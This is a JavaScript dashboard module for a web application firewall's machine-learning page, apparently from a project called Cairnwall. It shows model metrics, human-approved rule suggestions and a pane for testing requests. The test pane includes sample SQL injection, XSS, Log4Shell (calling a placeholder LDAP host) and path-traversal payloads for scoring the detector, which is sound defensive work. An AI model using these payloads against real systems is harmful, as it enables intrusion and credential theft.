// Learning & Model: the human-supervised loop that improves Cairnwall from detected attacks.

import { api, engineStatus, notConnected, CAT_LABEL } from '../core/api.js';
import { esc, fmt, dt, timeAgo, on } from '../core/util.js';
import { icon } from '../ui/icons.js';
import { pageHead, tabs, bindTabs, cardHead, badge, empty, skeleton, toast, confirmDialog, kpi, progress, help } from '../ui/components.js';
import { setQuery } from '../core/router.js';

const pctf = (v) => (v == null ? '-' : `${(v * 100).toFixed(1)}%`);

export function render(root, { query }) {
  let tab = ['model', 'suggestions', 'test', 'how'].includes(query.tab) ? query.tab : 'model';
  let poll = null;
  const offs = [];
  root.innerHTML = `${pageHead({ title: 'Learning & Model', sub: 'How Cairnwall improves: analyst labels and strong rule detections retrain the local ML model, and missed attacks become rule suggestions. A person approves every change to enforcement.' })}<div id="lp">${skeleton(6)}</div>`;
  const host = root.querySelector('#lp');

  engineStatus(true).then((st) => {
    if (!st) { host.innerHTML = notConnected('Learning & Model'); return; }
    host.innerHTML = `${tabs([{ id: 'model', label: 'Model & training', icon: 'sparkle' }, { id: 'suggestions', label: 'Rule suggestions' }, { id: 'test', label: 'Test a request' }, { id: 'how', label: 'How learning works' }], tab)}<div id="pane" class="mt-4"></div>`;
    offs.push(bindTabs(host, (t) => { tab = t; setQuery({ tab }); show(); }));
    show();
  });

  function show() {
    clearInterval(poll);
    host.querySelectorAll('[data-tab]').forEach((b) => b.classList.toggle('on', b.dataset.tab === tab));
    const pane = host.querySelector('#pane');
    ({ model, suggestions, test, how })[tab](pane);
  }

  // ------------------------------------------------------------------ model
  async function model(pane) {
    let d;
    try { d = await api.get('model'); } catch (e) { pane.innerHTML = `<div class="card">${empty({ title: 'Could not load model data', body: esc(e.message), ic: 'alert' })}</div>`; return; }
    const active = d.versions.find((v) => v.version === d.active) || {};
    const bm = active.metrics?.benchmark?.thresholds?.['90'] || {};
    const sh = active.metrics?.synthetic_holdout?.thresholds?.['90'] || {};
    const ah = active.metrics?.analyst_holdout?.thresholds?.['90'];
    const tr = d.training;
    pane.innerHTML = `
      <div class="grid g-4">
        ${kpi({ label: 'Active model', value: esc(d.active || '-'), meta: active.created ? `trained ${timeAgo(active.created * 1000)}` : '' })}
        ${kpi({ label: 'Benchmark detection', value: pctf(bm.recall), meta: `false positives ${pctf(bm.fpr)} at score ≥ 90`, tip: 'Hand-written benchmark of public attack payloads and tricky legitimate requests, kept separate from the training data.' })}
        ${kpi({ label: 'Analyst labels', value: fmt(d.labels.malicious + d.labels.benign), meta: `${fmt(d.labels.malicious)} malicious · ${fmt(d.labels.benign)} benign · ${fmt(d.labels.weak)} weak (auto)` })}
        ${kpi({ label: 'New labels since training', value: fmt(d.labels.new_since_train), meta: 'Retraining uses all labels' })}
      </div>
      <div class="card pad mt-4">
        <div class="row between wrap">${cardHead('Training', { sub: 'Synthetic bootstrap corpus + analyst labels (weight 3) + weak CRS labels (malicious only, capped per IP). About a minute on the server.' })}
          <button class="btn primary" id="retrain" ${tr.state === 'training' ? 'disabled' : ''}>${icon('refresh', 'sm')}Retrain now</button></div>
        <div id="trs">${trainingStatus(tr)}</div>
      </div>
      <div class="grid g-2 mt-4">
        <div class="card pad">${cardHead(`Active model ${esc(d.active || '')}: per-class detection`, { sub: 'Recall on the independent benchmark (score ≥ 50 for class attribution)' })}
          ${perClass(active.metrics?.benchmark)}</div>
        <div class="card pad">${cardHead('Evaluation sets', { tip: 'Synthetic holdout comes from the same generator as training, so it is optimistic. The benchmark and analyst-holdout sets are the honest measures.' })}
          <table class="dt"><thead><tr><th class="first">Set</th><th class="r">Samples</th><th class="r">Detection</th><th class="r last">False positives</th></tr></thead><tbody>
          <tr><td class="first">Independent benchmark</td><td class="r">${active.metrics?.benchmark?.n ?? '-'}</td><td class="r">${pctf(bm.recall)}</td><td class="r last">${pctf(bm.fpr)}</td></tr>
          <tr><td class="first">Held-out analyst labels</td><td class="r">${active.metrics?.analyst_holdout?.n ?? 0}</td><td class="r">${pctf(ah?.recall)}</td><td class="r last">${pctf(ah?.fpr)}</td></tr>
          <tr><td class="first">Synthetic holdout <span class="subtle small">(optimistic)</span></td><td class="r">${active.metrics?.synthetic_holdout?.n ?? '-'}</td><td class="r">${pctf(sh.recall)}</td><td class="r last">${pctf(sh.fpr)}</td></tr>
          </tbody></table>
          <p class="small muted mt-3">Rates are at the default ML operating threshold of 90/100. The WAF blocks on CRS evidence <i>or</i> ML ≥ threshold, so overall protection is higher than either alone.</p></div>
      </div>
      <div class="card mt-4"><div class="card-body">${cardHead('Model versions', { sub: 'A candidate must pass the evaluation gate (no worse than the current model) and be promoted by a person.' })}</div>
        <table class="dt"><thead><tr><th class="first">Version</th><th>Status</th><th>Trained</th><th>Data</th><th class="r">Benchmark detection / FP</th><th>Evaluation gate</th><th class="last"></th></tr></thead><tbody>
        ${d.versions.map((v) => {
          const b = v.metrics?.benchmark?.thresholds?.['90'] || {};
          const g = v.info?.gate;
          return `<tr><td class="first mono">${esc(v.version)}</td>
            <td>${badge(v.status, { active: 'good', candidate: 'info', rejected: 'critical', retired: '' }[v.status] || '')}</td>
            <td class="nowrap">${dt(v.created * 1000)}</td>
            <td class="small">${v.info?.source ? esc(v.info.source) : `${fmt(v.info?.analyst_labels || 0)} analyst + ${fmt(v.info?.weak_labels || 0)} weak labels`}</td>
            <td class="r num">${pctf(b.recall)} / ${pctf(b.fpr)}</td>
            <td>${g ? `<button class="btn xs ${g.passed ? '' : 'danger'}" data-gate="${esc(v.version)}">${g.passed ? icon('checkCircle', 'sm') + 'Passed' : icon('xCircle', 'sm') + 'Failed'}</button>` : '<span class="subtle small">-</span>'}</td>
            <td class="last nowrap">${v.status === 'candidate' ? `<button class="btn xs primary" data-promote="${esc(v.version)}" data-passed="${g?.passed ? 1 : 0}">Promote</button> <button class="btn xs" data-reject="${esc(v.version)}">Reject</button>` : v.status === 'retired' ? `<button class="btn xs" data-promote="${esc(v.version)}" data-passed="1">Roll back to this</button>` : ''}</td></tr>`;
        }).join('')}</tbody></table></div>`;
    pane.querySelector('#retrain').onclick = async () => {
      try { await api.post('model/retrain'); toast('Training started. The new model will appear as a candidate for review.', 'info'); startPoll(pane); } catch (e) { toast(esc(e.message), 'critical'); }
    };
    offs.push(on(pane, 'click', '[data-gate]', (e, b) => {
      const v = d.versions.find((x) => x.version === b.dataset.gate);
      const g = v.info.gate;
      confirmDialog({ title: `Evaluation gate for ${v.version}`, confirmLabel: 'Close', body: `<table class="dt"><thead><tr><th class="first">Check</th><th class="r">Candidate</th><th class="r">Current</th><th class="last"></th></tr></thead><tbody>${g.checks.map((c) => `<tr><td class="first">${esc(c.check)}</td><td class="r num">${c.candidate ?? '-'}</td><td class="r num">${c.current ?? '-'}</td><td class="last">${c.ok ? badge('OK', 'good') : badge('Fail', 'critical')}</td></tr>`).join('')}</tbody></table>
        <p class="small mt-3">Compared at ML threshold ${g.threshold}. Baseline was ${esc(v.info.baseline_version || '-')}. Trained by ${esc(v.info.trained_by || '-')}.</p>` });
    }));
    offs.push(on(pane, 'click', '[data-promote]', async (e, b) => {
      const passed = b.dataset.passed === '1';
      const r = await confirmDialog({ title: `Promote model ${b.dataset.promote}?`, confirmLabel: 'Promote', tone: passed ? 'primary' : 'danger', withComment: !passed,
        body: passed ? 'The edge will start scoring requests with this model immediately. You can roll back from this table at any time.' : '<b>This candidate failed the evaluation gate.</b> Promoting it may increase false positives or missed attacks. Give a reason (recorded in the audit log).' });
      if (!r) return;
      try { await api.post(`model/${b.dataset.promote}/promote`, passed ? {} : { override_reason: r.comment || 'override' }); toast(`Model ${esc(b.dataset.promote)} is now active.`, 'good'); model(pane); } catch (err) { toast(esc(err.message), 'critical'); }
    }));
    offs.push(on(pane, 'click', '[data-reject]', async (e, b) => {
      const r = await confirmDialog({ title: `Reject candidate ${b.dataset.reject}?`, confirmLabel: 'Reject', tone: 'danger', withComment: true, body: 'The candidate is kept for the record but will not be used.' });
      if (!r) return;
      await api.post(`model/${b.dataset.reject}/reject`, { note: r.comment });
      model(pane);
    }));
    if (tr.state === 'training') startPoll(pane);
  }

  function startPoll(pane) {
    clearInterval(poll);
    poll = setInterval(async () => {
      try {
        const st = await engineStatus(true);
        const tr = st?.model?.training;
        const el = pane.querySelector('#trs');
        if (el && tr) el.innerHTML = trainingStatus(tr);
        if (tr && tr.state !== 'training') { clearInterval(poll); model(pane); toast(esc(tr.message), tr.state === 'error' ? 'critical' : 'good'); }
      } catch (e) { /* keep polling */ }
    }, 2000);
  }

  // ------------------------------------------------------------------ suggestions
  async function suggestions(pane) {
    const { suggestions: list } = await api.get('suggestions');
    const pending = list.filter((s) => s.status === 'pending');
    const done = list.filter((s) => s.status !== 'pending');
    const card = (s) => `<div class="card pad">
      <div class="row between wrap"><div class="row">${badge(s.kind === 'rule' ? 'New detection rule' : 'Exclusion (false-positive fix)', s.kind === 'rule' ? 'critical' : 'good', s.kind === 'rule' ? 'shield' : 'sliders')}<b>${esc(s.title)}</b></div>
        <span class="small muted">${esc(s.id)} · ${timeAgo(s.created * 1000)}</span></div>
      <p class="small mt-2" style="line-height:1.6">${esc(s.rationale)}</p>
      <div class="row wrap small mt-2" style="gap:14px">${s.kind === 'rule'
        ? `<span>Backtest: <b>${fmt(s.backtest.benign_matches)}</b> of ${fmt(s.backtest.benign_checked)} known-benign requests match</span><span>Matches <b>${fmt(s.backtest.malicious_matches)}</b> of ${fmt(s.backtest.malicious_checked)} labelled attacks</span>`
        : `<span>${s.backtest.warning ? `<b style="color:var(--warning-ink)">${esc(s.backtest.warning)}</b>` : 'No labelled attacks on this path.'}</span>`}
        ${s.evidence?.event ? `<a href="#/live" data-ev="${esc(s.evidence.event)}">Source event ${esc(s.evidence.event)}</a>` : ''}</div>
      <div class="code mt-3" style="white-space:pre-wrap;overflow-wrap:anywhere">${esc(s.rule)}</div>
      ${s.status === 'pending' ? `<div class="row mt-3"><button class="btn primary sm" data-approve="${esc(s.id)}">${icon('check', 'sm')}Approve & deploy to WAF</button><button class="btn sm" data-sreject="${esc(s.id)}">Reject</button></div>`
        : `<div class="small muted mt-2">${esc(s.status)} by ${esc(s.decided_by || '-')} ${s.decided_ts ? timeAgo(s.decided_ts * 1000) : ''}</div>`}</div>`;
    pane.innerHTML = `<div class="banner info" style="margin-bottom:14px">${icon('info')}<div class="small">Suggestions appear when you label an event. An <b>attack that got through</b> produces a detection rule built from the fragment the ML model relied on, backtested against thousands of legitimate requests. A <b>blocked legitimate request</b> produces a narrowly scoped CRS exclusion. Approving one writes it into the Coraza configuration and hot-reloads the WAF. If Coraza rejects it, the change is rolled back automatically.</div></div>
      <h3 style="margin:0 0 10px">Pending (${pending.length})</h3>
      ${pending.length ? `<div class="col gap-3">${pending.map(card).join('')}</div>` : `<div class="card">${empty({ title: 'Nothing to review', body: 'Label events in the Live Monitor to generate suggestions.', ic: 'check' })}</div>`}
      ${done.length ? `<h3 style="margin:24px 0 10px">History</h3><div class="col gap-3">${done.map(card).join('')}</div>` : ''}`;
    offs.push(on(pane, 'click', '[data-approve]', async (e, b) => {
      const r = await confirmDialog({ title: 'Deploy this rule to the WAF?', confirmLabel: 'Approve & deploy', body: 'The rule is added to the live Coraza configuration and takes effect immediately on all traffic. You can disable or delete it under Engine & Rules.' });
      if (!r) return;
      b.disabled = true;
      try { const res = await api.post(`suggestions/${b.dataset.approve}/approve`); toast(esc(res.engine.message), res.engine.applied ? 'good' : 'warning'); suggestions(pane); }
      catch (err) { toast(esc(err.message), 'critical'); b.disabled = false; }
    }));
    offs.push(on(pane, 'click', '[data-sreject]', async (e, b) => { await api.post(`suggestions/${b.dataset.sreject}/reject`); suggestions(pane); }));
    offs.push(on(pane, 'click', '[data-ev]', async (e, b) => { e.preventDefault(); const m = await import('./live.js'); m.openLiveEvent(b.dataset.ev); }));
  }

  // ------------------------------------------------------------------ test
  function test(pane) {
    pane.innerHTML = `<div class="grid g-2">
      <div class="card pad">${cardHead('Test a request against the ML model', { sub: 'Scored by the active model only. Nothing is sent to the protected site and the WAF rules are not run here.' })}
        <div class="field"><label for="t-m">Method and URL path + query</label><div class="row"><select class="select" id="t-m" style="width:110px"><option>GET</option><option>POST</option><option>PUT</option></select>
          <input class="input mono grow" id="t-u" value="/search?q=' UNION SELECT username, password FROM users--"></div></div>
        <div class="field mt-3"><label for="t-ua">User-Agent</label><input class="input mono" id="t-ua" value="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0"></div>
        <div class="field mt-3"><label for="t-b">Body (optional)</label><textarea class="textarea mono" id="t-b" rows="4" placeholder='{"comment":"hello"}'></textarea></div>
        <div class="row wrap mt-3" style="gap:6px"><button class="btn primary" id="t-go">${icon('sparkle', 'sm')}Score request</button>
          ${[['SQLi', "/item?id=1 AND 1=CONVERT(int,(SELECT @@version))"], ['XSS', '/search?q=<svg/onload=alert(1)>'], ['Log4Shell', '/?q=${${lower:j}ndi:ldap://x.example/a}'], ['Traversal', '/download?file=..%252f..%252fetc%252fpasswd'], ['Benign', "/search?q=o'reilly books"], ['Benign 2', '/api/products?limit=20&offset=40&sort=price']]
            .map(([l, u]) => `<button class="btn xs" data-ex="${esc(u)}">${esc(l)}</button>`).join('')}</div></div>
      <div class="card pad" id="t-out">${empty({ title: 'No result yet', body: 'Score a request to see the class probabilities and the fragments the model relied on.', ic: 'sparkle' })}</div></div>`;
    offs.push(on(pane, 'click', '[data-ex]', (e, b) => { pane.querySelector('#t-u').value = b.dataset.ex; pane.querySelector('#t-go').click(); }));
    pane.querySelector('#t-go').onclick = async () => {
      const out = pane.querySelector('#t-out');
      try {
        const r = await api.post('test', { method: pane.querySelector('#t-m').value, uri: pane.querySelector('#t-u').value, headers: { 'user-agent': pane.querySelector('#t-ua').value }, body: pane.querySelector('#t-b').value });
        const p = r.prediction; const dtl = r.detail;
        if (!p) { out.innerHTML = empty({ title: 'Model not loaded yet', body: 'The seed model is still training. Try again in a minute.', ic: 'clock' }); return; }
        const probs = Object.entries(p.probs).sort((a, b) => b[1] - a[1]);
        let hl = esc(dtl.normalized);
        dtl.fragments.forEach((f) => { const t = esc(f.text); if (t.length >= 2) hl = hl.split(t).join(`<span class="hl">${t}</span>`); });
        out.innerHTML = `${cardHead('Result')}
          <div class="row" style="gap:18px;align-items:flex-end"><div class="mini-stat"><span>Attack score</span><b class="num" style="font-size:34px;color:${p.score >= 90 ? 'var(--critical-ink)' : p.score >= 50 ? 'var(--warning-ink)' : 'var(--good-ink)'}">${Math.round(p.score)}</b></div>
          <div class="mini-stat"><span>Verdict at threshold 90</span><b>${p.score >= 90 ? 'Would add a critical anomaly score (blocked in ML block mode)' : p.score >= 50 ? 'Suspicious, below the blocking threshold' : 'Looks legitimate'}</b></div></div>
          <div class="section-title mt-4">Class probabilities</div>
          ${probs.map(([c, v]) => `<div class="row" style="gap:10px;margin:4px 0"><span style="width:150px" class="small">${esc(CAT_LABEL[c] || c)}</span><div class="grow">${progress(v * 100, c === 'benign' ? 'good' : v > .5 ? 'critical' : '')}</div><span class="num small" style="width:52px;text-align:right">${(v * 100).toFixed(1)}%</span></div>`).join('')}
          <div class="section-title mt-4">Normalised input with influential fragments</div><div class="code" style="white-space:pre-wrap;overflow-wrap:anywhere">${hl}</div>
          ${dtl.signals.length ? `<div class="section-title mt-3">Other signals</div><div class="row wrap" style="gap:6px">${dtl.signals.map((s) => badge(`${s.feature} +${s.weight}`, 'outline')).join('')}</div>` : ''}
          ${r.decoded.length > 1 ? `<div class="section-title mt-3">Decoding layers</div>${r.decoded.map((l, i) => `<div class="code small" style="margin-bottom:4px;overflow-wrap:anywhere">${i ? 'layer ' + i : 'raw'}: ${esc(l)}</div>`).join('')}` : ''}`;
      } catch (e) { out.innerHTML = empty({ title: 'Request failed', body: esc(e.message), ic: 'alert' }); }
    };
  }

  // ------------------------------------------------------------------ explainer
  function how(pane) {
    pane.innerHTML = `<div class="card pad doc" style="max-width:none">
      <h2 style="margin-top:0">How Cairnwall learns, and what it will not do</h2>
      <div class="code" style="white-space:pre">request ─▶ forward_auth: ML scores URL + headers (≈1 ms) ─▶ Coraza: OWASP CRS + Cairnwall ML rule + learned rules ─▶ app
                                                                          │ JSON audit log
                                                                          ▼
     Live Monitor ◀── control plane joins ML score + rule matches, re-scores with body, explains the event
          │ analyst labels (malicious / benign)          strong CRS blocks (score ≥ 10) ─▶ weak "malicious" labels
          ▼
     retrain candidate ─▶ evaluation gate (benchmark + held-out labels, must not regress) ─▶ a person promotes it
     missed attack     ─▶ rule from ML fragment, backtested on benign traffic ─▶ a person approves ─▶ Coraza hot reload
     false positive    ─▶ narrowly scoped CRS exclusion ─▶ a person approves ─▶ Coraza hot reload</div>
      <h3>Why it is not fully automatic</h3>
      <ul><li><b>No automatic "benign" labels.</b> If the system learned that whatever got through was safe, an attacker could teach it to let their attacks in (data poisoning). Benign labels come only from people.</li>
        <li><b>Weak labels are capped per source IP</b>, so one noisy attacker cannot dominate the training data.</li>
        <li><b>Each candidate is compared with the current model</b> on an independent benchmark and on 20% of analyst labels held out of training. A regression fails the gate.</li>
        <li><b>Enforcement changes need approval:</b> model promotion, learned rules and exclusions. Auto-promote exists but is off by default and still requires the gate to pass.</li>
        <li><b>Everything is audited</b> under Engine & Rules → Audit log.</li></ul>
      <h3>About the model</h3>
      <p>The model is multinomial logistic regression over hashed character n-grams (3-5) and tokens of the decoded request, with request-shape features such as length, symbol density and the number of encoding layers. It is trained with AdaGrad in pure Python, with no external AI service and no data leaving the server. Choosing a linear model is deliberate: it runs in about a millisecond and every score can be traced back to the request fragments that caused it. The seed model is trained on a <b>synthetic</b> corpus generated from attack and benign grammars, and real-world accuracy improves as labelled traffic accumulates.</p>
      <h3>Limits to be aware of</h3>
      <ul><li>The ML layer scores the URL and headers inline. Bodies are scored after the decision (for monitoring and training). CRS inspects bodies inline.</li>
        <li>A small, human-labelled dataset can still contain mistakes, so review labels before retraining.</li>
        <li>This is not a replacement for fixing vulnerabilities in the application.</li></ul></div>`;
  }

  return () => { clearInterval(poll); offs.forEach((f) => f()); };
}

function trainingStatus(tr) {
  if (tr.state === 'training') return `<div class="row" style="gap:10px"><span class="spinner"></span><span class="small">${esc(tr.message || 'Training…')}</span></div><div class="mt-2">${progress((tr.progress || 0) * 100)}</div>`;
  if (tr.state === 'error') return `<div class="banner critical">${icon('xCircle')}<span class="small">${esc(tr.message)}</span></div>`;
  return `<span class="small muted">${esc(tr.message || 'Idle. Retraining also starts automatically after the configured number of new analyst labels.')}</span>`;
}

function perClass(m) {
  if (!m?.per_class) return empty({ title: 'No evaluation data', ic: 'sparkle' });
  return Object.entries(m.per_class).map(([c, v]) => `<div class="row" style="gap:10px;margin:6px 0"><span style="width:160px" class="small">${esc(CAT_LABEL[c] || c)} <span class="subtle">(${v.n})</span></span><div class="grow">${progress(v.recall * 100, v.recall >= .95 ? 'good' : v.recall >= .8 ? 'warning' : 'critical')}</div><span class="num small" style="width:52px;text-align:right">${(v.recall * 100).toFixed(0)}%</span></div>`).join('');
}
